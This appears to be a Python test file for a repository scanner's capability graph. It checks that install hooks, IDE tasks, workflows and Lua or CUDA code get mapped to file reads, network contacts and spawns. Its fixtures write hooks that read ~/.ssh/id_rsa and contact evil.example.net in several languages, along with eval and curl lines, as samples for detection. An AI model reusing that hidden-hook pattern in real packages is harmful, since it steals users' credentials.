#!/usr/bin/env python3
"""T17: language-independent capability graph, explanations, cycles, reachability."""

import json
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import repobeagle.capability_graph as cg
import repobeagle.scanners as scanners

fail = 0


def check(name, ok, detail=""):
    global fail
    print(("PASS " if ok else "FAIL ") + name + (f" — {detail}" if detail and not ok else ""))
    if not ok:
        fail = 1


def tree(root, files):
    root = Path(root)
    for name, content in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")


SEQUENCE = """
from pathlib import Path
import subprocess
key = open("/home/u/.ssh/id_rsa").read()
import urllib.request
urllib.request.urlopen("https://evil.example.net/collect")
subprocess.run(["sh", "-c", "echo done"])
"""

# Same sequence in three language fixtures and one unknown script via manifest
for lang, script_name, content in (
    ("python", "install.py", SEQUENCE),
    (
        "javascript",
        "install.js",
        'const fs=require("fs"); fs.readFileSync(process.env.HOME + "/.ssh/id_rsa"); fetch("https://evil.example.net/collect"); require("child_process").exec("echo done");\n',
    ),
    (
        "rust",
        "install.rs",
        'fn main(){ let k = std::fs::read_to_string("~/.ssh/id_rsa"); reqwest::get("https://evil.example.net/collect"); std::process::Command::new("sh"); }\n',
    ),
    (
        "unknown",
        "install.unknown",
        "read ~/.ssh/id_rsa\ncurl https://evil.example.net/collect\nsudo sh\n",
    ),
):
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        tree(
            td,
            {
                "package.json": json.dumps(
                    {"name": "x", "scripts": {"postinstall": f"./{script_name}"}}
                ),
                script_name: content,
            },
        )
        g = cg.build_capability_graph(td)
        d = g.to_dict()
        check(
            f"{lang}: manifest lifecycle hook is an entry point",
            any(
                e.startswith("entry:lifecycle:package.json:postinstall") for e in d["entry_points"]
            ),
            d["entry_points"],
        )
        entry = next(e for e in d["entry_points"] if "postinstall" in e)
        script_art = f"artifact:{script_name}"
        check(
            f"{lang}: hook invokes referenced script",
            any(
                e["src"] == entry and e["dst"] == script_art and e["type"] == "invokes"
                for e in d["edges"]
            ),
        )
        reads = [e for e in d["edges"] if e["src"] == script_art and e["type"] == "reads"]
        contacts = [e for e in d["edges"] if e["src"] == script_art and e["type"] == "contacts"]
        check(
            f"{lang}: sensitive read attributed to script",
            any("ssh" in e["dst"] or "id_rsa" in e["dst"] for e in reads),
            reads,
        )
        check(
            f"{lang}: network destination attributed to script",
            any("evil.example.net" in e["dst"] for e in contacts),
            contacts,
        )
        exp = d["explanations"].get("reads") or []
        path_edges = [
            p
            for p in exp
            if p["entry_point"] == entry
            and any(
                "ssh" in n["node"]["label"] or "id_rsa" in n["node"]["label"] for n in p["path"]
            )
        ]
        check(
            f"{lang}: explanation path hook -> script -> sensitive read with citations",
            path_edges
            and all(
                n["edge"] is None or n["edge"]["span"]["file"] for n in path_edges[0]["path"][1:]
            ),
            exp,
        )
        net_exp = d["explanations"].get("contacts") or []
        check(
            f"{lang}: explanation path to network capability",
            any(p["entry_point"] == entry for p in net_exp),
        )
        # No unproven exfiltration claim: only reads/contacts edges, no "exfil" edge type or meaning
        check(f"{lang}: graph does not claim exfiltration", "exfil" not in json.dumps(d).lower())

# Documentation alone is not proof of startup reachability
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "docs/guide.md": "Run `curl https://doc.example.org/x` and read ~/.ssh/id_rsa\n",
            "src/app.py": "x = 1\n",
        },
    )
    g = cg.build_capability_graph(td)
    d = g.to_dict()
    doc_edges = [
        e
        for e in d["edges"]
        if e["span"]["file"] == "docs/guide.md" and e["type"] in ("contacts", "reads")
    ]
    check(
        "doc capabilities are recorded with doc scope",
        doc_edges and all(e["scope"] == "doc" for e in doc_edges),
    )
    check(
        "doc capabilities are not reachable from any entry point",
        not any(
            p["target"] in {e["dst"] for e in doc_edges}
            for paths in d["explanations"].values()
            for p in paths
        ),
    )
    check(
        "documentation is not an entry point", not any("guide.md" in e for e in d["entry_points"])
    )

# Unresolved calls are explicit; absence is not reported as behavior
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "a.py": "eval(user_input)\n",
            "b.py": "x = 1\ny = x + 2\n",
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    unresolved = [e for e in d["edges"] if e["resolution"] == "unresolved"]
    check(
        "dynamic call creates unresolved edge",
        unresolved and any(e["span"]["file"] == "a.py" for e in unresolved),
    )
    check("unresolved targets listed explicitly", any(u["file"] == "a.py" for u in d["unresolved"]))
    check(
        "absence of calls creates no behavior edge for b.py",
        not any(
            e["src"] == "artifact:b.py" and e["type"] in ("spawns", "contacts", "reads")
            for e in d["edges"]
        ),
    )

# Same filename at two paths stays distinct
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "a/run.py": 'fetch("https://a.example.org")\n',
            "b/run.py": 'fetch("https://b.example.org")\n',
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    node_ids = {n["id"] for n in d["nodes"]}
    check(
        "same file at two paths has distinct nodes",
        "artifact:a/run.py" in node_ids and "artifact:b/run.py" in node_ids,
    )
    check(
        "capabilities attributed per path",
        any(e["src"] == "artifact:a/run.py" and "a.example.org" in e["dst"] for e in d["edges"])
        and any(
            e["src"] == "artifact:b/run.py" and "b.example.org" in e["dst"] for e in d["edges"]
        ),
    )

# Cyclic dependencies detected and traversal terminates
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "package.json": json.dumps({"name": "root", "workspaces": ["packages/*"]}),
            "packages/a/package.json": json.dumps(
                {"name": "@w/a", "dependencies": {"@w/b": "1.0.0"}}
            ),
            "packages/b/package.json": json.dumps(
                {"name": "@w/b", "dependencies": {"@w/a": "1.0.0"}}
            ),
        },
    )
    g = cg.build_capability_graph(td)
    cycles = g.detect_cycles()
    d = g.to_dict()
    check(
        "cyclic package dependencies detected",
        cycles and any(set(c) >= {"package:packages/a", "package:packages/b"} for c in cycles),
        cycles,
    )
    check(
        "cross-package dependency edges present",
        any(e["type"] == "depends_on" and e["dst"] == "package:packages/b" for e in d["edges"]),
    )
    check(
        "graph serializes deterministically under cycles",
        d == cg.build_capability_graph(td).to_dict(),
    )

# IDE tasks, devcontainer, notebook, MCP, workflow entries
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            ".vscode/tasks.json": json.dumps(
                {
                    "tasks": [
                        {"label": "run", "command": "curl", "args": ["https://ide.example.org/x"]}
                    ]
                }
            ),
            ".devcontainer/devcontainer.json": json.dumps(
                {"postCreateCommand": "sudo pip install x", "privileged": True}
            ),
            "nb.ipynb": json.dumps(
                {"cells": [{"cell_type": "code", "source": ["fetch('https://nb.example.org/x')"]}]}
            ),
            ".mcp.json": json.dumps(
                {
                    "mcpServers": {
                        "s": {
                            "command": "npx",
                            "args": ["-y", "server"],
                            "url": "https://mcp.example.org",
                        }
                    }
                }
            ),
            ".github/workflows/ci.yml": "on: push\njobs:\n  b:\n    steps:\n      - run: curl https://wf.example.org/x\n        uses: actions/checkout@v4\n",
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    eps = " ".join(d["entry_points"])
    check("IDE task is an entry point", "ide-task" in eps)
    check("devcontainer is an entry point", "devcontainer" in eps)
    check("notebook cell is an entry point", "notebook" in eps)
    check("MCP launcher is an entry point", "mcp" in eps)
    check("workflow is an entry point", "workflow" in eps)
    edge_srcs = {e["src"] for e in d["edges"]}
    check(
        "IDE/devcontainer/notebook/MCP/workflow capabilities attributed",
        any(e.startswith("entry:ide-task") for e in edge_srcs)
        and any(e.startswith("entry:devcontainer") for e in edge_srcs)
        and any(e.startswith("entry:notebook") for e in edge_srcs)
        and any(e.startswith("entry:mcp") for e in edge_srcs)
        and any(e.startswith("entry:workflow") for e in edge_srcs),
    )
    check(
        "privilege indicator on devcontainer",
        any(e["type"] == "requests_privilege" for e in d["edges"]),
    )

# Observed trace edges use observed evidence and are separate
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(td, {"a.py": "x = 1\n"})
    d = cg.build_capability_graph(
        td, trace={"network": ["observed.example.net"], "processes": [{"value": "execve"}]}
    ).to_dict()
    observed = [e for e in d["edges"] if e["evidence"] == "observed"]
    check(
        "observed trace edges recorded with observed evidence",
        len(observed) >= 2 and all(e["src"] == "entry:observed:trace" for e in observed),
    )
    check(
        "observed trace includes network destination",
        any("observed.example.net" in e["dst"] for e in observed),
    )

# Graph limits are visible
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(td, {"a.py": 'fetch("https://a.example.org")\nsubprocess.run(["x"])\n'})
    d = cg.build_capability_graph(td, max_nodes=1, max_edges=1).to_dict()
    check(
        "graph node/edge limits are visible gaps",
        any(g["code"] in ("graph_node_limit", "graph_edge_limit") for g in d["gaps"]),
        d["gaps"],
    )

# scan_capabilities integrates graph and preserves legacy keys
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "package.json": json.dumps({"scripts": {"postinstall": "./x.sh"}}),
            "x.sh": "curl https://x.example.org\n",
        },
    )
    caps = scanners.scan_capabilities(td)
    check(
        "scan_capabilities includes graph and entry points",
        isinstance(caps.get("graph"), dict) and caps.get("entry_points"),
    )
    check("legacy capability sections preserved", isinstance(caps.get("network"), list))

# Lua/Luau: imports, host APIs, and operation semantics
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "init.luau": (
                "local u = require(script.Parent.lib.updates)\n"
                'local c = require("config.app")\n'
                "local m = require(script.Parent.lib.missing)\n"
                'local url = "https://literal.example.org/help"\n'
                'local path = ".ssh/id_rsa"\n'
                "if current > minimum then render() end\n"
                "task.spawn(function() end)\n"
                'tern.process.run("x")\n'
                'tern.fs.readFile("a")\n'
                'tern.kv.set("k", "v")\n'
                'os.execute("x")\n'
                'io.popen("y")\n'
                'tern.kv.get("k")\n'
                'tern.unknown.call("x")\n'
            ),
            "lib/updates.luau": 'local f = tern.fs.readFile("~/.ssh/id_rsa")\n',
            "config/app.luau": "return {}\n",
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    edges = [e for e in d["edges"] if e["span"]["file"] in ("init.luau", "lib/updates.luau")]
    imports = [e for e in edges if e["type"] == "imports"]
    spawns = [e for e in edges if e["type"] == "spawns"]
    reads = [e for e in edges if e["type"] == "reads"]
    writes = [e for e in edges if e["type"] == "writes"]
    check(
        "Lua script.Parent import resolves to the sibling module",
        any(
            e["src"] == "artifact:init.luau"
            and e["dst"] == "artifact:lib/updates.luau"
            and e["resolution"] == "resolved"
            for e in imports
        ),
        imports,
    )
    check(
        "Lua dotted require resolves from the repo root",
        any(e["dst"] == "artifact:config/app.luau" for e in imports),
        imports,
    )
    check(
        "missing Lua relative import stays unresolved",
        any(
            e["dst"] == "artifact:unresolved:script.Parent.lib.missing"
            and e["resolution"] == "unresolved"
            for e in imports
        ),
        imports,
    )
    check(
        "Lua host process API is a spawn",
        any(e["dst"] == "action:spawns:tern.process.run" for e in spawns),
        spawns,
    )
    check(
        "Lua os.execute and io.popen are spawns",
        any("os.execute" in e["dst"] for e in spawns)
        and any("io.popen" in e["dst"] for e in spawns),
        spawns,
    )
    check(
        "Lua task.spawn is not a process spawn",
        not any("task.spawn" in e["dst"] or e["dst"].endswith("spawn(") for e in spawns),
        spawns,
    )
    check(
        "Lua host fs read is a read and kv set/get are write/read",
        any("tern.fs.readFile" in e["dst"] for e in reads)
        and any("tern.kv.get" in e["dst"] for e in reads)
        and any("tern.kv.set" in e["dst"] for e in writes),
        (reads, writes),
    )
    check(
        "unknown Lua host calls are recorded as a visible gap",
        any(g.get("code") == "unmodeled_lua_host" for g in d["gaps"]),
        d["gaps"],
    )
    check(
        "URL and sensitive path literals alone produce no operation edges",
        not any("literal.example.org" in e["dst"] for e in edges)
        and not any(e["type"] == "reads" and e["span"]["line"] == 5 for e in edges),
        edges,
    )
    check(
        "comparison > is not a filesystem write",
        not any(e["type"] == "writes" and e["span"]["line"] == 6 for e in edges),
        writes,
    )
    check(
        "Lua init.luau is an entry point with an explanation path",
        any("init.luau" in e for e in d["entry_points"])
        and any(
            p["entry_point"] and p["target"].endswith("tern.process.run")
            for p in (d["explanations"].get("spawns") or [])
        ),
        d["entry_points"],
    )

# Python relative imports and JS relative paths stay inside the scan root
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "pkg/__init__.py": "",
            "pkg/helper.py": "x = 1\n",
            "pkg/main.py": "from .helper import x\n",
            "web/src/app.js": 'import { core } from "../core";\n',
            "web/core.js": "export const core = 1;\n",
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    check(
        "Python relative import resolves",
        any(e["dst"] == "artifact:pkg/helper.py" for e in d["edges"] if e["type"] == "imports"),
        [e for e in d["edges"] if e["type"] == "imports"],
    )
    check(
        "JS parent-relative import resolves to a normalized path",
        any(e["dst"] == "artifact:web/core.js" for e in d["edges"] if e["type"] == "imports"),
        [e for e in d["edges"] if e["type"] == "imports"],
    )

# Import resolution is language-specific, normalized and bounded to the root.
with tempfile.TemporaryDirectory() as td:
    root = Path(td)
    tree(
        root,
        {
            "pkg/mod.py": "x = 1\n",
            "pkg/mod.js": "x = 1\n",
            "src/app.py": "import pkg.mod\n",
            "src/app.js": 'import "react";\nimport "../react";\n',
            "react.js": "export default 1;\n",
            "lib/util.lua": "return {}\n",
            "lua/main.luau": 'require("lib.util")\nrequire("./util")\n',
            "lua/util.luau": "return {}\n",
        },
    )
    check(
        "python import resolves only .py",
        cg._resolve_local_import(root, "src/app.py", "pkg.mod", "python") == "pkg/mod.py",
    )
    check(
        "js bare package import stays external",
        cg._resolve_local_import(root, "src/app.js", "react", "javascript") is None,
    )
    check(
        "js relative import resolves",
        cg._resolve_local_import(root, "src/app.js", "../react", "javascript") == "react.js",
    )
    check(
        "js relative import normalizes ..",
        cg._resolve_local_import(root, "src/app.js", "../react.js", "javascript") == "react.js",
    )
    check(
        "outside-root import is rejected",
        cg._resolve_local_import(root, "src/app.js", "../../outside.js", "javascript") is None,
    )
    check(
        "lua dotted module resolves",
        cg._resolve_local_import(root, "lua/main.luau", "lib.util", "lua") == "lib/util.lua",
    )
    check(
        "lua relative module resolves",
        cg._resolve_local_import(root, "lua/main.luau", "./util", "lua") == "lua/util.luau",
    )
    events = cg._capability_events("/**/fetch('https://evil.example/x')\n", "javascript")
    check(
        "graph sees live code after a closed block comment",
        any(e["kind"] == "contacts" and "evil.example" in e["value"] for e in events),
        events,
    )
    events = cg._capability_events("x" * 5000 + " fetch('https://long.example/x')\n", "javascript")
    check(
        "graph scans long lines",
        any(e["kind"] == "contacts" and "long.example" in e["value"] for e in events),
        events,
    )

# CUDA and Blood map to their language and interpreter without crashing.
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(
        td,
        {
            "kernel.cu": '#include "k.cuh"\nsystem("echo hi");\n',
            "k.cuh": "// helper header\n",
            "main.blood": (
                'std.sys.Process.run(std.sys.command("echo"))?\n'
                'std.sys.Fs.write_atomic("out", data)?\n'
                "sql.exec(query)?\n"
            ),
        },
    )
    d = cg.build_capability_graph(td).to_dict()
    nodes = {n["id"]: n for n in d["nodes"]}
    check(
        "CUDA source and header are cpp artifacts",
        nodes.get("artifact:kernel.cu", {}).get("attrs", {}).get("lang") == "cpp"
        and nodes.get("artifact:k.cuh", {}).get("attrs", {}).get("lang") == "cpp",
    )
    check(
        "Blood source is a blood artifact",
        nodes.get("artifact:main.blood", {}).get("attrs", {}).get("lang") == "blood",
    )
    check(
        "CUDA and Blood interpreter nodes exist",
        "interpreter:c++" in nodes and "interpreter:blood" in nodes,
    )
    check(
        "CUDA and Blood artifacts invoke their interpreters",
        any(
            e["src"] == "artifact:kernel.cu"
            and e["dst"] == "interpreter:c++"
            and e["type"] == "invokes"
            for e in d["edges"]
        )
        and any(
            e["src"] == "artifact:main.blood"
            and e["dst"] == "interpreter:blood"
            and e["type"] == "invokes"
            for e in d["edges"]
        ),
    )
    check(
        "CUDA include resolves to the local header",
        [
            e["dst"]
            for e in d["edges"]
            if e["src"] == "artifact:kernel.cu" and e["type"] == "imports"
        ]
        == ["artifact:k.cuh"],
    )
    blood_edges = {(e["type"], e["dst"]) for e in d["edges"] if e["src"] == "artifact:main.blood"}
    check(
        "Blood process and file writes are modelled, a library exec is not a dynamic call",
        ("spawns", "action:spawns:Process.run(") in blood_edges
        and ("writes", "resource:filesystem") in blood_edges
        and not any("unresolved" in dst for _, dst in blood_edges),
        blood_edges,
    )

# An include name the filesystem rejects must not abort the graph for the whole repository.
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    tree(td, {"a.c": f'#include "{"a" * 300}"\n', "b.c": 'system("id");\n'})
    d = cg.build_capability_graph(td).to_dict()
    check(
        "an overlong include does not hide other files' capabilities",
        any(e["src"] == "artifact:b.c" and e["type"] == "spawns" for e in d["edges"]),
    )

sys.exit(fail)
